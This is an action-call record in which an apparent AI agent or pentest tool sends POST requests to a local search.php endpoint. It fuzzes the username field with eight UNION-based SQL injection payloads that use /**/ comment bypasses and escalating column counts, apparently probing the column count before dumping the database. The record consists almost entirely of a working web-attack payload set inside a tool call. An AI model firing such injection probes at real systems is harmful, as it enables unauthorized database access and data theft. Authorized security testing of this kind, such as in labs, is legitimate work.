# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"form":{"username":"{{params(p)}}"},"fuzztag":true,"max-requests":8,"method":"POST","url":"http://127.0.0.1:8080/search.php","variables":{"p":["admin'/**/union/**/select/**/1,2,3,4,5,6,7,8","admin'/**/union/**/select/**/1,2,3,4,5,6,7,8,9","admin'/**/union/**/select/**/1,2,3,4,5,6,7,8,9,10","admin","admin'/**/union/**/select/**/1,2,3,4,5,6,7,8,9,10,11,12","admin'/**/union/**/select/**/1,2,3,4,5,6,7,8,9,10,11,12,13,14,15","x'/**/union/**/select/**/1,2,3,4,5,6,7,8","x'/**/union/**/select/**/1,2,3,4,5,6,7,8,9,10"]}},"identifier":"search_dump_probe"}
```

